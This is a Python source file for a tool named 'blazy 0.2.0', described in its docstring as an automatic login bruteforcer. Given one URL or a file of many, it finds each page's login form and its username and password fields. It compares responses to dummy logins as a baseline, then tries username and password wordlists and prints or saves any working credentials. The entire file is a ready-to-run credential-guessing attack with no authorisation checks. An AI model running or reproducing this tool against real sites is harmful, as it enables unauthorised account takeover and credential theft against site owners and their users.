"""
We are creating a login bruteforcer that works
on any given webpage without any manual user input, just a url.
"""


import re
import sys
import argparse
import core.config as mem
from core.output import json_output
from core.requester import requester
from urllib.parse import urlparse
from core.anamoly import define, compare
from core.parser import get_login_form
from core.utils import prepare_request, identify_fields

from core.colors import green, yellow, end

parser = argparse.ArgumentParser()
parser.add_argument('-i', help='all kind of input', dest='input', required=True)
parser.add_argument('-oJ', help='all kind of input', dest='json_output')
parser.add_argument('-t', help='http timeout', dest='timeout', default=10, type=float)

args = parser.parse_args()
mem.var = vars(args)

print("\n    blazy 0.2.0\n")

usernames = []
passwords = []

def gen_payload(username, password, location, inputs):
	payload = {}
	for input_obj in inputs:
		if input_obj['name'] == location['password']:
			payload[input_obj['name']] = password
		elif input_obj['name'] == location['username']:
			payload[input_obj['name']] = username
		else:
			payload[input_obj['name']] = input_obj['value']
	payload['form'] = 'submit'
	return payload

def bruteforce(url, inputs, locations, factors):
	payload = {}
	for user in usernames:
		for password in passwords:
			payload = gen_payload(user, password, locations, inputs)
			response = requester(url, payload)
			if compare(response, factors) != "":
				return user, password, payload
	return '', '', ''


def error_message(code):
	messages = {
		'request_failed': 'could not fetch target page',
		'login_form_not_found': 'no login form detected',
		'field_identification_failed': 'could not identify username/password fields',
		'baseline_request_failed': 'failed while building baseline responses',
		'no_valid_credentials': 'no matching credential pair found',
	}
	return messages.get(code, 'unknown error')

def process_url(url):
	response = requester(url, method='get')
	if not response:
		return '', '', '', 'request_failed'

	html = response.text
	login_form = get_login_form(html)

	if not login_form:
		return '', '', '', 'login_form_not_found'

	full_url = prepare_request(url, login_form)
	locations = identify_fields(login_form['inputs'])
	if not locations['username'] or not locations['password']:
		return '', '', '', 'field_identification_failed'
	payload_1 = gen_payload("gsdug", "zf89h.eVui", locations, login_form['inputs'])
	response_1 = requester(full_url, payload_1)
	if not response_1:
		return '', '', '', 'baseline_request_failed'
	payload_2 = gen_payload("djgug", "zf59h.eBux", locations, login_form['inputs'])
	response_2 = requester(full_url, payload_2)
	if not response_2:
		return '', '', '', 'baseline_request_failed'
	factors = define(response_1, response_2)

	username, password, payload = bruteforce(full_url, login_form['inputs'], locations, factors)
	if not username:
		return '', '', '', 'no_valid_credentials'

	return username, password, payload, ''

def init_db():
	with open('./db/usernames.txt', 'r') as usernames_file:
		for line in usernames_file:
			usernames.append(line.rstrip('\n'))

	with open('./db/passwords.txt', 'r') as usernames_file:
		for line in usernames_file:
			passwords.append(line.rstrip('\n'))

def main():
	init_db()
	if not mem.var['input']:
		print('Please provide input using -i')
		quit()
	if re.search("^https?://", mem.var['input']):
		username, password, result, error = process_url(mem.var['input'])
		if not username:
			print("%s[-]%s %s: %s" % (yellow, end, mem.var['input'], error_message(error)))
			return
		if mem.var['json_output']:
			output = json_output(result)
			if mem.var['json_output'] == '-':
				print(output)
				quit()
			with open(mem.var['json_output'], 'a+') as json_file:
				json_file.write(output + "\n")
		else:
			print("%s>>%s %s" % (green, end, mem.var['input']))
			print("  %suser:%s %s" % (green, end, username))
			print("  %spass:%s %s" % (green, end, password))
	else:
		with open(mem.var['input'], 'r') as url_file:
			count = 0
			for line in url_file:
				count += 1
				print("Progress: %i" % count, end="\r")
				url = line.rstrip('\n')
				if re.search("^https?://", url):
					username, password, result, error = process_url(url)
					if not username:
						print("%s[-]%s %s: %s" % (yellow, end, url, error_message(error)))
						continue
					if mem.var['json_output']:
						output = json_output(result)
						if mem.var['json_output'] == '-':
							print(output)
							quit()
						with open(mem.var['json_output'], 'a+') as json_file:
							json_file.write(output + "\n")
					else:
						print("%s[+]%s %s" % (green, end, url))
						print("  %suser:%s %s" % (green, end, username))
						print("  %spass:%s %s" % (green, end, password))
				else:
					print("%s[-]%s skipping non-http input: %s" % (yellow, end, url))

if __name__ == '__main__':
    main()
